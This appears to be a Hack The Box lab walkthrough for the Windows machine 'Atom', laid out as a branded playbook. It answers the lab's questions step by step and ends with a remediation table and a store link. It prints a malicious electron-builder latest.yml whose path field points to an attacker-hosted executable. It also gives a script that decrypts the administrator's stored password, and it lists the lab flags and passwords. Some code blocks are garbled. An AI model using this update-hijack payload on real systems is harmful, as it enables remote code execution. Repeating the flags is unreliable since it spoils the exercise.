# ⚡ SecLabs Playbook: Atom

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Windows-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Atom** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Atom` |
| **Platform** | Hack The Box |
| **OS** | Windows |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** On what port does Atom have a service listening that is an in-memory key-value database?

* **Observed Evidence / Output:** 6379

![step_01.png](./images/step_01.png)

**According to the Internal QA Documentation, to initiate the QA process, place the updated in one of the _________ folders.**

* **Observed Evidence / Output:** client 

![step_02.png](./images/step_02.png)

![step_03.png](./images/step_03.png)

**When installed on a Windows host, to what domain does the Heed application reach out for updates?**

* **Observed Evidence / Output:** updates.atom.htb

![step_04.png](./images/step_04.png)

![step_05.png](./images/step_05.png)

> **Assessment Query / Target Milestone:** What is the relative path on `updates.atom.htb` for the YAML file that the application attempts to get?

* **Observed Evidence / Output:** latest.yml

![step_06.png](./images/step_06.png)

```jsx

f="$(find . -path '*$PLUGINSDIR/app-64.7z' | head -n 1)"
echo "[*] bundle: $f"
[ -z "$f" ] && echo "[x] No encontré $PLUGINSDIR/app-64.7z" && exit 1

7z x "$f" -oapp64 >/dev/null

> **Assessment Query / Target Milestone:** find app64 -iname 'app-update.yml' -print -exec sh -c 'echo "==== {} ===="; sed -n "1,120p" "{}"' \;

> **Assessment Query / Target Milestone:** find app64 -iname 'app.asar' -o -iname '*.asar'

ASAR="$(find app64 -iname 'app.asar' | head -n1)"
if [ -n "$ASAR" ]; then
  mkdir -p app_unpacked
  npx --yes asar extract "$ASAR" app_unpacked
  # Busca cadenas de actualización dentro del código
  rg -n -i 'updates\.atom\.htb|app-update\.yml|latest\.yml|client' app_unpacked || \
  grep -RniE 'updates\.atom\.htb|app-update\.yml|latest\.yml|client' app_unpacked
fi

APPYML="$(find app64 app_unpacked -iname 'app-update.yml' | head -n1)"
if [ -n "$APPYML" ]; then
  BASE_URL="$(awk -F: '/^\s*url:\s*/{sub(/^[[:space:]]+/,"",$2); gsub(/[[:space:]\r]/,"",$2); print $2; exit}' "$APPYML")"
  echo "[+] BASE_URL = $BASE_URL"
  REL_PATH="/$(echo "$BASE_URL" | sed -E 's~https?://updates\.atom\.htb/?~~')/latest.yml"
  REL_PATH="$(echo "$REL_PATH" | sed 's#//#/#g')"
  echo "[+] Relative path = $REL_PATH"
fi

```

**This tool is built with a solution for packaging and distributing Electron applications with auto-update. What is the name of that solution?**

* **Observed Evidence / Output:** electron-builder

![step_07.png](./images/step_07.png)

```jsx

7z x 'heedv1 Setup 1.0.0.exe' -oheed_exe >/dev/null
7z x 'heed_exe/$PLUGINSDIR/app-64.7z' -oheed_app >/dev/null
asar extract heed_app/resources/app.asar app_src
grep -RniE 'electron([ -]?builder|[ -]?forge|[ -]?packager)|electron-updater|autoUpdater|publish|nsis|squirrel' app_src

```

**There is a remote code execution vulnerability in applications built with this version of Electron-Builder by messing with two fields `latest.yml` file. One is the `url` field. What is the other?**

* **Observed Evidence / Output:** path

![step_08.png](./images/step_08.png)

> **Assessment Query / Target Milestone:** What user is the update server running as?

* **Observed Evidence / Output:** jason

```jsx
version: 1.2.3
path: http://10.10.14.13/s'hell.exe
sha512: f9591dfb72032915d0b00ef68fc7424ec8676f5fc847ea334e5997c55f127b1711169905390a976850862f8e6347c6c2cb9be5c25276670814592540655472d6
```

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

> **Assessment Query / Target Milestone:** Submit the flag located on the jason user's desktop.

* **Observed Evidence / Output:** 198223a783ecef7054f632a8128ab4f2

![step_11.png](./images/step_11.png)

> **Assessment Query / Target Milestone:** What is the password to access Redis?

* **Observed Evidence / Output:** kidvscat_yes_kidvscat

![step_12.png](./images/step_12.png)

> **Assessment Query / Target Milestone:** What is the administrator user's password on Atom?

* **Observed Evidence / Output:** kidvscat_admin_@123

![step_13.png](./images/step_13.png)

![step_14.png](./images/step_14.png)

```jsx
import base64
from des import *
hash = base64.b64decode('Odh7N3L9aVQ8/srdZgG2hIR0SSJoJKGi'.encode('utf-8'))
key = DesKey(b"7ly6UznJ")
print(key.decrypt(hash,initial=b"XuVUm5fR",padding=True).decode('utf-8'))

```

**Submit the flag located on the administrator user's desktop.**

* **Observed Evidence / Output:** c1c0218bebc9f832da67e8a589afadb9

![step_15.png](./images/step_15.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Apply zero-trust ingress filtering, patch exposed service to latest vendor release, and mandate MFA. | `powershell -Command "Test-NetConnection -ComputerName $TARGET_IP -Port $EXPOSED_PORT"` |
| **Local Privilege Escalation** | Implement LAPS for local administrator password rotation and audit token privileges. | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
